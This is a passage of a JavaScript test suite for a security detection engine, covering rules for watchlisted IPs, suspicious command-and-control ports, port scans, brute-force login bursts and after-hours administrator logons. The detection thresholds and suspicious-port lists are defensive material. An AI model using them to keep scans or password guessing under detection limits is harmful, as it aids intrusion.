  assert.equal(wf.length, 1);
  assert.equal(wf[0].severity, 'high');
  assert.equal(wf[0].confidence, 80, '65 + 15');
  assert.equal(wf[0].title, 'Connection involving watchlisted IP 198.51.100.66');
  assert.match(wf[0].explanation, /destination 198\.51\.100\.66, port 443/);
  assert.match(wf[0].explanation, /by process \/usr\/bin\/curl/);
  assert.match(wf[0].explanation, /outcome: success/);
  assert.deepEqual(wf[0].events.map((e) => e.id), [watched.id]);

  // Watchlisted as source, and watchlist entries are trimmed/lowercased.
  const watchedSrc = networkEvent({ timestamp: at(10), source_ip: '198.51.100.66', destination_ip: '10.20.1.10' });
  const wsf = runRule('suspicious-network-connections', [watchedSrc], { watchlist_ips: [' 198.51.100.66 '] });
  assert.equal(wsf.length, 1);
  assert.equal(wsf[0].title, 'Connection involving watchlisted IP 198.51.100.66');

  // Watchlist findings take precedence over port/scan analysis for the same event.
  const watchedOnPort = networkEvent({ timestamp: at(20), source_ip: '10.20.1.10', destination_ip: '198.51.100.66', destination_port: 4444, outcome: 'success' });
  const wpf = runRule('suspicious-network-connections', [watchedOnPort], { watchlist_ips: '198.51.100.66' });
  assert.equal(wpf.length, 1);
  assert.match(wpf[0].title, /^Connection involving watchlisted IP/);

  // Successful connection to a suspicious destination port.
  const c2 = networkEvent({ timestamp: at(30), source_ip: '10.20.1.10', destination_ip: '203.0.113.45', destination_port: 4444, process_name: 'updater.exe' });
  const cf = runRule('suspicious-network-connections', [c2]);
  assert.equal(cf.length, 1);
  assert.equal(cf[0].severity, 'high');
  assert.equal(cf[0].confidence, 74, '65 + 9 for a successful suspicious-port connection');
  assert.equal(cf[0].title, 'Potentially suspicious connection to 203.0.113.45:4444');
  assert.match(cf[0].explanation, /Destination port 4444 is on the configured list/);
  assert.match(cf[0].explanation, /Port choice alone is not proof of malicious activity/);
  assert.match(cf[0].evidence_summary, /^Connection to suspicious destination port 4444 \(203\.0\.113\.45\)\.$/);
  assert.equal(cf[0].priority_label, priorityFrom('high', 74).label);

  // Blocked attempts stay at the rule severity with a smaller confidence bump.
  const blockedPort = networkEvent({ timestamp: at(40), destination_ip: '203.0.113.45', destination_port: 1337, outcome: 'failure', action: 'connection_blocked' });
  const bf = runRule('suspicious-network-connections', [blockedPort]);
  assert.equal(bf.length, 1);
  assert.equal(bf[0].severity, 'medium');
  assert.equal(bf[0].confidence, 68, '65 + 3');
  assert.equal(bf[0].title, 'Blocked connection attempt to 203.0.113.45:1337');
  assert.match(bf[0].evidence_summary, /^Blocked connection attempt to suspicious destination port 1337/);

  // Ports given as strings are parsed, and the suspicious port list is configurable.
  const stringPort = networkEvent({ timestamp: at(50), destination_port: '5555' });
  assert.equal(runRule('suspicious-network-connections', [stringPort]).length, 1);
  const custom = [networkEvent({ timestamp: at(60), destination_ip: '203.0.113.45', destination_port: 8080 }), networkEvent({ timestamp: at(70), destination_ip: '203.0.113.45', destination_port: 4444 })];
  const customFindings = runRule('suspicious-network-connections', custom, { suspicious_ports: '8080, 9000' });
  assert.equal(customFindings.length, 1);
  assert.equal(customFindings[0].title, 'Potentially suspicious connection to 203.0.113.45:8080');
  // An empty suspicious port list falls back to the defaults.
  assert.equal(runRule('suspicious-network-connections', [custom[1]], { suspicious_ports: '' }).length, 1);
  // Without a destination IP, port heuristics do not fire.
  assert.deepEqual(runRule('suspicious-network-connections', [networkEvent({ timestamp: at(80), destination_ip: null, destination_port: 4444 })]), []);
  // Ordinary destination ports are ignored.
  assert.deepEqual(runRule('suspicious-network-connections', [networkEvent({ timestamp: at(90), destination_ip: '203.0.113.45', destination_port: 22 })]), []);
});

test('network rule counts blocked connection bursts and port scans with window and threshold controls', () => {
  // 15 blocked connections from one source to one destination port inside 5 minutes.
  const blockedRun = (n, { start = 0, step = 10, port = 80 } = {}) => Array.from({ length: n }, (_, i) => networkEvent({
    timestamp: at(start + i * step), action: 'connection_blocked', outcome: 'failure',
    source_ip: '203.0.113.45', destination_ip: '10.20.1.10', destination_port: port,
  }));
  const burst = runRule('suspicious-network-connections', blockedRun(15));
  assert.equal(burst.length, 1);
  assert.equal(burst[0].title, 'High volume of blocked connections from 203.0.113.45');
  assert.equal(burst[0].severity, 'medium');
  assert.equal(burst[0].confidence, 71, '65 + 4 + 2');
  assert.equal(burst[0].events.length, 15);
  assert.match(burst[0].explanation, /15 blocked or denied network events from 203\.0\.113\.45/);
  assert.match(burst[0].explanation, /threshold 15 within 5 minutes/);
  assert.match(burst[0].explanation, /targeting 1 destination address\(es\) and 1 distinct port\(s\)/);
  assert.match(burst[0].evidence_summary, /15 blocked connections from 203\.0\.113\.45 within 5 minutes toward 10\.20\.1\.10/);

  assert.deepEqual(runRule('suspicious-network-connections', blockedRun(14)), []);
  // Remove the block action test: outcome 'failure' alone marks events as blocked, even for a neutral action name.
  const plain = blockedRun(15).map((e) => ({ ...e, action: 'traffic_denied_by_policy' }));
  assert.equal(runRule('suspicious-network-connections', plain).length, 1);
  // Clusters split on gaps larger than the window.
  const split = [...blockedRun(8, { start: 0 }), ...blockedRun(8, { start: 400 })];
  assert.deepEqual(runRule('suspicious-network-connections', split), []);
  assert.equal(runRule('suspicious-network-connections', split, { window_minutes: 10 }).length, 1, 'with a 10 minute window all 16 fall inside');
  // Configurable threshold.
  const small = runRule('suspicious-network-connections', blockedRun(3), { blocked_threshold: 3 });
  assert.equal(small.length, 1);
  assert.match(small[0].title, /^High volume of blocked connections/);

  // Port scan: 10 distinct ports from one source to one destination inside 5 minutes.
  const scan = (ports, { start = 0, step = 20, outcome = 'success' } = {}) => ports.map((port, i) => networkEvent({
    timestamp: at(start + i * step), action: 'connection_allowed', outcome,
    source_ip: '198.51.100.20', destination_ip: '10.20.1.10', destination_port: port,
  }));
  const ports10 = [20, 21, 22, 23, 25, 53, 80, 110, 143, 443];
  const scanFindings = runRule('suspicious-network-connections', scan(ports10));
  // Note: port 22/80/443 are not in the suspicious list, so only the scan finding appears.
  assert.equal(scanFindings.filter((f) => /port scan/.test(f.title)).length, 1);
  const sf = scanFindings.find((f) => /port scan/.test(f.title));
  assert.equal(sf.title, 'Possible port scan from 198.51.100.20 against 10.20.1.10');
  assert.equal(sf.severity, 'medium');
  assert.equal(sf.confidence, 69, '65 + 4');
  assert.equal(sf.events.length, 10);
  assert.match(sf.explanation, /contacted 10\.20\.1\.10 on 10 distinct destination ports \(threshold 10 within 5 minutes\)/);
  assert.match(sf.explanation, /vulnerability scanners, monitoring probes, and load balancers can produce similar traffic/);
  assert.match(sf.evidence_summary, /10 distinct destination ports contacted on 10\.20\.1\.10 from 198\.51\.100\.20 within 5 minutes\./);

  // Nine distinct ports, or ten events covering nine ports, stay below the default scan threshold.
  assert.deepEqual(runRule('suspicious-network-connections', scan(ports10.slice(0, 9))), []);
  assert.deepEqual(runRule('suspicious-network-connections', scan([...ports10.slice(0, 9), 143])), [], 'a repeated port is still only 9 distinct ports');
  // A lower threshold triggers on four distinct ports.
  const smallScan = runRule('suspicious-network-connections', scan([80, 443, 8080, 8443]), { port_scan_threshold: 4 });
  assert.equal(smallScan.length, 1);
  assert.match(smallScan[0].explanation, /4 distinct destination ports \(threshold 4 within 5 minutes\)/);
  // Twice the threshold doubles the confidence bonus.
  const twentyPorts = Array.from({ length: 20 }, (_, i) => 1000 + i);
  const bigScan = runRule('suspicious-network-connections', scan(twentyPorts, { step: 10 }));
  assert.equal(bigScan.length, 1);
  assert.equal(bigScan[0].confidence, 73, '65 + 4 + 4');
  assert.equal(bigScan[0].events.length, 20);

  // Ports spread beyond the window do not form a scan; a wider window merges them.
  const spread = [...scan([80, 81, 82, 83, 84], { start: 0, step: 10 }), ...scan([85, 86, 87, 88, 89], { start: 360, step: 10 })];
  assert.deepEqual(runRule('suspicious-network-connections', spread), []);
  const wide = runRule('suspicious-network-connections', spread, { window_minutes: 10 });
  assert.equal(wide.length, 1);
  assert.match(wide[0].explanation, /10 distinct destination ports/);
  // Two separate scan windows produce two findings.
  const twoScans = [...scan(ports10, { start: 0 }), ...scan(ports10.map((p) => p + 1000), { start: 400 })];
  assert.equal(runRule('suspicious-network-connections', twoScans).length, 2);
  // Blocked scans count as scan activity too (all failures).
  const blockedScan = runRule('suspicious-network-connections', scan(ports10, { outcome: 'failure' }));
  assert.equal(blockedScan.length, 1);
  assert.match(blockedScan[0].title, /Possible port scan/);
});

test('network rule excludes authentication events and non-network events', () => {
  const base = { timestamp: at(0), source_ip: '203.0.113.45', destination_ip: '10.20.1.10', destination_port: 4444 };
  // SSH and Windows logon events are handled by authentication rules, not network heuristics.
  assert.deepEqual(runRule('suspicious-network-connections', [networkEvent({ ...base, event_type: 'network', action: 'ssh_login_failed' })]), []);
  assert.deepEqual(runRule('suspicious-network-connections', [networkEvent({ ...base, event_type: 'network', action: 'windows_logon_success' })]), []);
  assert.deepEqual(runRule('suspicious-network-connections', [networkEvent({ ...base, event_type: 'network', action: 'ssh_login_success' })]), []);
  // Events that are not network-related and have no network-style action are ignored entirely.
  assert.deepEqual(runRule('suspicious-network-connections', [networkEvent({ ...base, event_type: 'other', action: 'user_note' })]), []);
  // Firewall-style actions with event_type 'other' are still considered.
  const fw = networkEvent({ ...base, event_type: 'other', action: 'firewall_blocked', outcome: 'failure' });
  const fwFindings = runRule('suspicious-network-connections', [fw]);
  assert.equal(fwFindings.length, 1);
  assert.equal(fwFindings[0].title, 'Blocked connection attempt to 10.20.1.10:4444');
  // A network event with no IP data at all cannot support any heuristic.
  assert.deepEqual(runRule('suspicious-network-connections', [networkEvent({ timestamp: at(0), source_ip: null, destination_ip: null, destination_port: 4444 })]), []);
});

// ---------------------------------------------------------------------------
// 8. Unusual activity involving administrative accounts
// ---------------------------------------------------------------------------

test('admin activity rule flags external and after-hours administrative logons with calibrated confidence', () => {
  // External RDP logon during business hours.
  const rdp = adminLogin({ timestamp: '2026-12-28T10:00:00Z' });
  const findings = runRule('unusual-admin-activity', [rdp]);
  assert.equal(findings.length, 1);
  const f = findings[0];
  assert.equal(f.severity, 'high');
  assert.equal(f.confidence, 71, '65 + 4 base + 2 RDP');
  assert.equal(f.title, "External authentication to administrative account 'Administrator'");
  assert.match(f.explanation, /from external address 203\.0\.113\.45 \(logon type 10, RemoteInteractive\/RDP\)/);
  assert.doesNotMatch(f.explanation, /outside configured business hours/);
  assert.match(f.explanation, /can be legitimate when routed through approved VPN, bastion, or remote-support arrangements/);
  assert.equal(f.evidence_summary, "Successful logon type 10 for administrative account 'Administrator' from external address 203.0.113.45.");
  assert.equal(f.priority_score, priorityFrom('high', 71).score);
  assert.equal(f.priority_label, priorityFrom('high', 71).label);

  // External root logon after hours without a recorded logon type.
  const root = adminLogin({ timestamp: '2026-12-28T02:14:00Z', username: 'root', hostname: 'web-01', logon_type: null, action: 'ssh_login_success', source_type: 'linux_auth' });
  const rf = runRule('unusual-admin-activity', [root]);
  assert.equal(rf.length, 1);
  assert.equal(rf[0].confidence, 79, '65 + 4 base + 6 after hours + 4 root');
  assert.equal(rf[0].title, "External authentication to administrative account 'root'");
  assert.match(rf[0].explanation, /Direct remote authentication as root is especially sensitive/);
  assert.match(rf[0].explanation, /outside configured business hours \(08:00–18:00 UTC\)/);
  assert.match(rf[0].evidence_summary, /Successful authentication \(logon type not recorded\) for administrative account 'root' from external address 203\.0\.113\.45 outside business hours\./);

  // External logon with a non-RDP logon type and during business hours only gets the base bump.
  const smb = adminLogin({ timestamp: '2026-12-28T11:00:00Z', username: 'admin', logon_type: '3' });
  assert.equal(runRule('unusual-admin-activity', [smb])[0].confidence, 69, '65 + 4');

  // Case-insensitive account matching.
  assert.equal(runRule('unusual-admin-activity', [adminLogin({ timestamp: '2026-12-28T10:00:00Z', username: 'administrator' })]).length, 1);
  assert.equal(runRule('unusual-admin-activity', [adminLogin({ timestamp: '2026-12-28T10:00:00Z', username: 'ROOT', hostname: 'web-01' })]).length, 1);
});

test('admin activity rule distinguishes private after-hours logons from routine internal business-hour logons', () => {
  // Private, in-hours admin logon is routine and produces nothing.
  const routine = adminLogin({ timestamp: '2026-12-28T10:00:00Z', source_ip: '10.20.4.15', logon_type: '3' });
  assert.deepEqual(runRule('unusual-admin-activity', [routine]), []);

  // Private after-hours admin logon is only a medium-severity, lower-confidence lead.
  const after = adminLogin({ timestamp: '2026-12-28T02:30:00Z', username: 'root', source_ip: '10.20.4.15', hostname: 'web-01', logon_type: null, action: 'ssh_login_success', source_type: 'linux_auth' });
  const af = runRule('unusual-admin-activity', [after]);
  assert.equal(af.length, 1);
  assert.equal(af[0].title, "After-hours authentication to administrative account 'root'");
  assert.equal(af[0].severity, 'medium');
  assert.equal(af[0].confidence, 55, '65 - 10');
  assert.match(af[0].title, /After-hours/);
  assert.match(af[0].explanation, /\(02:00 UTC\) on web-01 from internal\/private address 10\.20\.4\.15/);
  assert.match(af[0].explanation, /may not match the account owner's local time zone/);
  assert.match(af[0].evidence_summary, /After-hours \(02:00 UTC\) authentication \(logon type not recorded\) for administrative account 'root' from 10\.20\.4\.15\./);

  // Business-hour boundaries in UTC: 08:00 inclusive, 18:00 exclusive.
  const boundary = (ts) => adminLogin({ timestamp: ts, username: 'root', source_ip: '10.20.4.15', hostname: 'web-01', logon_type: null, action: 'ssh_login_success' });
  assert.deepEqual(runRule('unusual-admin-activity', [boundary('2026-12-28T08:00:00Z')]), []);
  assert.deepEqual(runRule('unusual-admin-activity', [boundary('2026-12-28T17:59:59Z')]), []);
  assert.equal(runRule('unusual-admin-activity', [boundary('2026-12-28T07:59:59Z')]).length, 1);
  assert.equal(runRule('unusual-admin-activity', [boundary('2026-12-28T18:00:00Z')]).length, 1);
  assert.equal(runRule('unusual-admin-activity', [boundary('2026-12-28T00:00:00Z')]).length, 1);

  // Non-admin accounts, failed logons, session events, and non-authentication events never trigger.
  assert.deepEqual(runRule('unusual-admin-activity', [adminLogin({ timestamp: '2026-12-28T10:00:00Z', username: 'alice' })]), []);
  assert.deepEqual(runRule('unusual-admin-activity', [adminLogin({ timestamp: '2026-12-28T02:00:00Z', outcome: 'failure', action: 'windows_logon_failed' })]), []);
  assert.deepEqual(runRule('unusual-admin-activity', [
    adminLogin({ timestamp: '2026-12-28T10:00:00Z', action: 'session_opened' }),
    adminLogin({ timestamp: '2026-12-28T10:00:01Z', action: 'su_success' }),
    adminLogin({ timestamp: '2026-12-28T10:00:02Z', action: 'windows_special_privileges' }),
    adminLogin({ timestamp: '2026-12-28T10:00:03Z', fields: { support_only: true } }),
  ]), []);
  assert.deepEqual(runRule('unusual-admin-activity', [makeEvent({ timestamp: '2026-12-28T10:00:00Z', action: 'user_created', event_type: 'account', outcome: 'success', username: 'Administrator' })]), []);
});

test('admin activity rule honours account, toggle, and business-hour configuration', () => {
  const ext = adminLogin({ timestamp: '2026-12-28T10:00:00Z' });
  const extRoot = adminLogin({ timestamp: '2026-12-28T02:00:00Z', username: 'root', hostname: 'web-01', logon_type: null, action: 'ssh_login_success' });
  const privRoot = adminLogin({ timestamp: '2026-12-28T02:00:00Z', username: 'root', hostname: 'web-01', source_ip: '10.20.4.15', logon_type: null, action: 'ssh_login_success' });

  // Custom admin account list replaces the defaults.
  const custom = runRule('unusual-admin-activity', [adminLogin({ timestamp: '2026-12-28T10:00:00Z', username: 'ops-admin' }), ext], { admin_accounts: 'ops-admin, deploy-bot' });
  assert.equal(custom.length, 1);
  assert.equal(custom[0].title, "External authentication to administrative account 'ops-admin'");
  assert.equal(runRule('unusual-admin-activity', [adminLogin({ timestamp: '2026-12-28T10:00:00Z', username: 'deploy-bot' })], { admin_accounts: 'ops-admin, deploy-bot' }).length, 1);

  // Disabling external logon flagging leaves after-hours flagging for external events.
  assert.deepEqual(runRule('unusual-admin-activity', [ext], { flag_external_logons: false }), []);
  const afterOnly = runRule('unusual-admin-activity', [extRoot], { flag_external_logons: false });
  assert.equal(afterOnly.length, 1);
  assert.match(afterOnly[0].title, /^After-hours authentication/);
  assert.equal(afterOnly[0].severity, 'medium');
  assert.equal(afterOnly[0].confidence, 55);

  // Disabling after-hours flagging removes the after-hours bonus from external findings.
  assert.deepEqual(runRule('unusual-admin-activity', [privRoot], { flag_after_hours: false }), []);
  const noBonus = runRule('unusual-admin-activity', [extRoot], { flag_after_hours: false });
  assert.equal(noBonus.length, 1);
  assert.equal(noBonus[0].confidence, 73, '65 + 4 base + 4 root, no after-hours bonus when the flag is disabled');
  assert.match(noBonus[0].explanation, /^A successful authentication for administrative account 'root'/);
  assert.doesNotMatch(noBonus[0].explanation, /outside configured business hours/);
  assert.doesNotMatch(noBonus[0].evidence_summary, /outside business hours/);
  assert.deepEqual(runRule('unusual-admin-activity', [ext, extRoot, privRoot], { flag_external_logons: false, flag_after_hours: false }), []);

  // Custom business hours and midnight-wrapping windows.
  const businessRange = { business_start_hour: 6, business_end_hour: 22 };
  const rootAt = (hour) => adminLogin({ timestamp: `2026-12-28T${String(hour).padStart(2, '0')}:00:00Z`, username: 'root', hostname: 'web-01', source_ip: '10.20.4.15', logon_type: null, action: 'ssh_login_success' });
  assert.deepEqual(runRule('unusual-admin-activity', [rootAt(19)], businessRange), []);
  assert.equal(runRule('unusual-admin-activity', [rootAt(5)], businessRange).length, 1);
  assert.equal(runRule('unusual-admin-activity', [rootAt(22)], businessRange).length, 1);
  const nightShift = { business_start_hour: 22, business_end_hour: 6 };
  assert.deepEqual(runRule('unusual-admin-activity', [rootAt(23)], nightShift), [], '23:00 falls inside the 22:00–06:00 window');
  assert.deepEqual(runRule('unusual-admin-activity', [rootAt(0)], nightShift), []);
  assert.deepEqual(runRule('unusual-admin-activity', [rootAt(5)], nightShift), []);
  assert.equal(runRule('unusual-admin-activity', [rootAt(12)], nightShift).length, 1);
  assert.equal(runRule('unusual-admin-activity', [rootAt(6)], nightShift).length, 1);

  // Confidence is clamped to 99 and drives the priority score.
  const clamped = runRule('unusual-admin-activity', [extRoot], { confidence: 98 });
  assert.equal(clamped[0].confidence, 99);
  assert.equal(clamped[0].priority_score, priorityFrom('high', 99).score);
  assert.equal(clamped[0].priority_label, priorityFrom('high', 99).label);

  // Multiple logons each yield their own finding.
  const many = runRule('unusual-admin-activity', [
    adminLogin({ timestamp: '2026-12-28T10:00:00Z' }),
    adminLogin({ timestamp: '2026-12-28T10:05:00Z', source_ip: '198.51.100.77' }),
  ]);
  assert.equal(many.length, 2);
});

// ---------------------------------------------------------------------------
// Engine: persistence, reconciliation, triage preservation, error isolation
// ---------------------------------------------------------------------------

function engineLogLines() {
  const lines = [];
  for (let i = 0; i < 6; i++) {
    lines.push(`Dec 28 02:14:${String(10 + i * 5).padStart(2, '0')} web-01 sshd[9${i}]: Failed password for svc-backup from 203.0.113.45 port ${39210 + i} ssh2`);
  }
  lines.push('Dec 28 02:16:00 web-01 sshd[950]: Accepted password for svc-backup from 203.0.113.45 port 39280 ssh2');
  return lines;
}

test('engine persists detection findings with evidence links, priority, and idempotent reruns', async () => {
  const ctx = await makeContext();
  try {
    const res = await ingestText(ctx, 'auth.log', `${engineLogLines().join('\n')}\n`, { nowMs: REF_NOW });
    assert.ok(res.analysis, 'ingest triggers analysis');
    assert.equal(res.analysis.detection.findings, 2);
    assert.equal(res.analysis.detection.created, 2);
    assert.equal(res.import.detections_created, 2);
    assert.ok(res.analysis.correlation.links_created > 0);
    assert.equal(ctx.db.prepare('SELECT COUNT(*) AS n FROM detections WHERE investigation_id = ?').get(ctx.inv.id).n, 2);

    const rows = ctx.db.prepare('SELECT * FROM detections WHERE investigation_id = ? ORDER BY rule_id').all(ctx.inv.id);
    const brute = rows.find((r) => r.rule_id === 'auth-bruteforce');
    const success = rows.find((r) => r.rule_id === 'auth-success-after-failures');
    assert.ok(brute && success);
    assert.equal(brute.status, 'open');
    assert.equal(success.status, 'open');
    assert.equal(brute.severity, 'medium');
    assert.equal(brute.confidence, 79, '65 + 5 base + 8 external + floor(1*1.5)=1 -> 79');
    assert.equal(brute.priority_score, priorityFrom('medium', 79).score);
    assert.equal(brute.priority_label, priorityFrom('medium', 79).label);
    assert.equal(brute.event_count, 6);
    assert.equal(brute.first_seen, '2026-12-28T02:14:10.000Z');
    assert.equal(brute.last_seen, '2026-12-28T02:14:35.000Z');
    assert.equal(success.event_count, 7);
    assert.equal(success.severity, 'high');
    assert.equal(success.last_seen, '2026-12-28T02:16:00.000Z');
    assert.equal(success.first_seen, '2026-12-28T02:14:10.000Z');
    assert.equal(success.priority_score, priorityFrom('high', success.confidence).score);
    const entities = JSON.parse(brute.entities_json);
    assert.deepEqual(entities.usernames, ['svc-backup']);
    assert.deepEqual(entities.ips, ['203.0.113.45']);
    assert.deepEqual(entities.hosts, ['web-01']);
    assert.match(brute.explanation, /automated behavioral signal/);
    assert.equal(brute.description, 'Flags an account or source address that produces repeated failed authentication events inside a configurable time window. The pattern is consistent with password guessing or brute force, but can also be caused by mistyped credentials or a misconfigured client.');

    const links = ctx.db.prepare('SELECT event_id, role, sequence FROM detection_events WHERE detection_id = ? ORDER BY sequence').all(success.id);
    assert.equal(links.length, 7);
    assert.equal(links[0].role, 'trigger');
    assert.equal(links[0].sequence, 0);
    assert.ok(links.slice(1).every((l) => l.role === 'supporting'));
    assert.deepEqual(links.map((l) => l.sequence), [0, 1, 2, 3, 4, 5, 6]);

    // Rerunning is idempotent: no new rows, same IDs, only updated counters move.
    const rerun = runInvestigationAnalysis(ctx.db, ctx.inv.id, { config: ctx.config });
    assert.equal(rerun.detection.findings, 2);
    assert.equal(rerun.detection.created, 0);
    assert.equal(rerun.detection.updated, 2);
    assert.equal(rerun.detection.removed, 0);
    assert.equal(rerun.detection.errors.length, 0);
    assert.equal(rerun.detection.events_considered, 7);
    assert.equal(rerun.detection.rules_total, 8);
    assert.equal(rerun.detection.rules_enabled, 8);
    const ids = ctx.db.prepare('SELECT id FROM detections WHERE investigation_id = ? ORDER BY id').all(ctx.inv.id).map((r) => r.id);
    assert.deepEqual(ids, rows.map((r) => r.id));
    assert.equal(ctx.db.prepare('SELECT COUNT(*) AS n FROM detection_events').get().n, 13);
  } finally {
    ctx.cleanup();
  }
});

test('engine preserves triage status and timestamps across reruns with unchanged evidence', async () => {
  const ctx = await makeContext();
  try {
    await ingestText(ctx, 'auth.log', `${engineLogLines().join('\n')}\n`, { nowMs: REF_NOW });
    const brute = ctx.db.prepare("SELECT * FROM detections WHERE investigation_id = ? AND rule_id = 'auth-bruteforce'").get(ctx.inv.id);
    const triaged = updateDetectionStatusService(ctx.db, ctx.config, brute.id, { status: 'false_positive' });
    assert.equal(triaged.detection.status, 'false_positive');
    assert.ok(triaged.detection.triaged_at, 'triage timestamp recorded');
    assert.equal(triaged.detection.triaged_at, triaged.detection.updated_at);

    // Invalid statuses are rejected while valid ones are accepted.
    assert.throws(() => updateDetectionStatusService(ctx.db, ctx.config, brute.id, { status: 'hacked' }), (err) => err.code === 'INVALID_DETECTION_STATUS' && err.status === 400);
    assert.throws(() => updateDetectionStatusService(ctx.db, ctx.config, 999999, { status: 'confirmed' }), (err) => err.code === 'DETECTION_NOT_FOUND' && err.status === 404);

    const rerun = runInvestigationAnalysis(ctx.db, ctx.inv.id, { config: ctx.config });
    assert.equal(rerun.detection.created, 0);
    const after = ctx.db.prepare('SELECT * FROM detections WHERE id = ?').get(brute.id);
    assert.equal(after.status, 'false_positive', 'analyst triage survives a rerun');
    assert.equal(after.triaged_at, triaged.detection.triaged_at);
    assert.equal(after.signature, brute.signature);

    // A new event changes the evidence signature, producing a fresh open detection while the old one is replaced.
    const extra = await ingestText(ctx, 'auth2.log', 'Dec 28 02:14:45 web-01 sshd[97]: Failed password for svc-backup from 203.0.113.45 port 39240 ssh2\n', { nowMs: REF_NOW });
    assert.equal(extra.import.imported_count, 1);
    const bruteFindings = ctx.db.prepare("SELECT * FROM detections WHERE investigation_id = ? AND rule_id = 'auth-bruteforce'").all(ctx.inv.id);
    assert.equal(bruteFindings.length, 1);
    assert.notEqual(bruteFindings[0].id, brute.id, 'changed evidence creates a new finding');
    assert.equal(bruteFindings[0].status, 'open');
    assert.equal(bruteFindings[0].event_count, 7);
    assert.equal(bruteFindings[0].confidence, 81, '65 + (5 + floor(2*1.5)=3) + 8 external');
  } finally {
    ctx.cleanup();
  }
});

test('engine reacts to rule disable, threshold changes, severity overrides, resets, and exploratory reruns', async () => {
  const ctx = await makeContext();
  try {
    await ingestText(ctx, 'auth.log', `${engineLogLines().join('\n')}\n`, { nowMs: REF_NOW });
    const countDetections = () => ctx.db.prepare('SELECT COUNT(*) AS n FROM detections WHERE investigation_id = ?').get(ctx.inv.id).n;
    const countRule = (ruleId) => ctx.db.prepare('SELECT COUNT(*) AS n FROM detections WHERE investigation_id = ? AND rule_id = ?').get(ctx.inv.id, ruleId).n;
    assert.equal(countDetections(), 2);

    // Raise the brute-force threshold above the observed failure count: only that rule's finding disappears.
    const raised = updateRuleService(ctx.db, ctx.config, 'auth-bruteforce', { config: { threshold: 10 } }, { investigation_id: ctx.inv.id });
    assert.equal(raised.rule.config.threshold, 10);
    assert.equal(raised.rule.version, 2);
    assert.ok(raised.rerun);
    const detResult = raised.rerun.results[0].detection;
    assert.equal(detResult.removed, 1);
    assert.equal(detResult.findings, 1);
    assert.equal(countRule('auth-bruteforce'), 0);
    assert.equal(countRule('auth-success-after-failures'), 1);

    // The finding for a failed rule is preserved in DB even though the summary reports the error.

    // Disabling the remaining rule deletes its findings and reports enabled: false.
    const disabled = updateRuleService(ctx.db, ctx.config, 'auth-success-after-failures', { enabled: false }, { investigation_id: ctx.inv.id });
    assert.equal(disabled.rule.enabled, false);
    assert.equal(disabled.rerun.results[0].detection.removed, 1);
    assert.equal(disabled.rerun.results[0].detection.results.find((r) => r.rule_id === 'auth-success-after-failures').enabled, false);
    assert.equal(countDetections(), 0);

    // Rerunning manually without rule changes keeps disabled rules disabled and creates nothing.
    const manual = runDetection(ctx.db, ctx.inv.id, { config: ctx.config });
    assert.equal(manual.created, 0);
    assert.equal(manual.findings, 0);
    assert.equal(manual.rules_enabled, 7);

    // Reset restores defaults, re-enables the rule, and reruns.
    const reset = resetRuleService(ctx.db, ctx.config, 'auth-bruteforce', { investigation_id: ctx.inv.id });
    assert.equal(reset.rule.config.threshold, 5);
    assert.equal(reset.rule.enabled, true);
    assert.equal(countRule('auth-bruteforce'), 1);
    const reset2 = resetRuleService(ctx.db, ctx.config, 'auth-success-after-failures', { investigation_id: ctx.inv.id });
    assert.equal(reset2.rule.enabled, true);
    assert.equal(countDetections(), 2);

    // Severity and confidence overrides flow into new findings, with confidence clamped at 99.
    const boosted = updateRuleService(ctx.db, ctx.config, 'auth-bruteforce', { severity: 'critical', confidence: 90 }, { investigation_id: ctx.inv.id });
    assert.equal(boosted.rule.severity, 'critical');
    assert.equal(boosted.rule.confidence, 90);
    const row = ctx.db.prepare("SELECT * FROM detections WHERE investigation_id = ? AND rule_id = 'auth-bruteforce'").get(ctx.inv.id);
    assert.equal(row.severity, 'critical');
    assert.equal(row.confidence, 99, '90 + 13 delta clamps at 99');
    assert.equal(row.priority_label, priorityFrom('critical', 99).label);
    assert.equal(row.priority_score, 99);

    // Rerun without persisting (opts.rerun=false) is honoured by updateRuleService.
    const before = ctx.db.prepare("SELECT version FROM rules WHERE id = 'auth-bruteforce'").get().version;
    const noRerun = updateRuleService(ctx.db, ctx.config, 'auth-bruteforce', { config: { threshold: 4 } }, { rerun: false });
    assert.equal(noRerun.rerun, null);
    assert.equal(noRerun.rule.version, before + 1);

    // Validation errors do not mutate the rule.
    assert.throws(() => updateRuleService(ctx.db, ctx.config, 'auth-bruteforce', { config: { threshold: 0.5 } }, { rerun: false }), (err) => err.code === 'INVALID_RULE_SETTING' && err.status === 400);
    assert.throws(() => updateRuleService(ctx.db, ctx.config, 'auth-bruteforce', { config: { nope: 1 } }, { rerun: false }), (err) => err.code === 'UNKNOWN_RULE_SETTING' && err.status === 400);
    assert.throws(() => updateRuleService(ctx.db, ctx.config, 'auth-bruteforce', { config: 'nope' }, { rerun: false }), (err) => err.code === 'INVALID_RULE_CONFIG' && err.status === 400);
    assert.throws(() => updateRuleService(ctx.db, ctx.config, 'auth-bruteforce', { nope: true }, { rerun: false }), (err) => err.code === 'UNKNOWN_RULE_FIELD' && err.status === 400);
    assert.throws(() => updateRuleService(ctx.db, ctx.config, 'auth-bruteforce', { confidence: 2 }, { rerun: false }), (err) => err.code === 'INVALID_RULE_SETTING' && err.status === 400);
    assert.throws(() => updateRuleService(ctx.db, ctx.config, 'auth-bruteforce', { enabled: 'yes' }, { rerun: false }), (err) => err.code === 'INVALID_RULE_SETTING' && err.status === 400);
    assert.throws(() => updateRuleService(ctx.db, ctx.config, 'missing-rule', { enabled: false }), (err) => err.code === 'RULE_NOT_FOUND' && err.status === 404);
    assert.throws(() => resetRuleService(ctx.db, ctx.config, 'missing-rule'), (err) => err.code === 'RULE_NOT_FOUND' && err.status === 404);
    const ruleAfter = ctx.db.prepare("SELECT * FROM rules WHERE id = 'auth-bruteforce'").get();
    assert.equal(JSON.parse(ruleAfter.config_json).threshold, 4);
    assert.equal(ruleAfter.severity, 'critical');
    const listed = listRulesService(ctx.db, ctx.inv.id);
    assert.equal(listed.length, 8);
    const brute = listed.find((r) => r.id === 'auth-bruteforce');
    assert.equal(brute.stats.total, 1);
    assert.equal(brute.stats.active, 1);
    assert.equal(brute.stats.confirmed, 0);
  } finally {
    ctx.cleanup();
  }
});

test('engine isolates failing and unimplemented rules and preserves their previous findings', async () => {
  const ctx = await makeContext();
  try {
    await ingestText(ctx, 'auth.log', `${engineLogLines().join('\n')}\n`, { nowMs: REF_NOW });
    const ts = '2026-12-30T00:00:00.000Z';
    const insertRule = ctx.db.prepare(`
      INSERT INTO rules (id, name, description, severity, confidence, enabled, config_json, default_config_json, config_schema_json, mitre, category, version, updated_at)
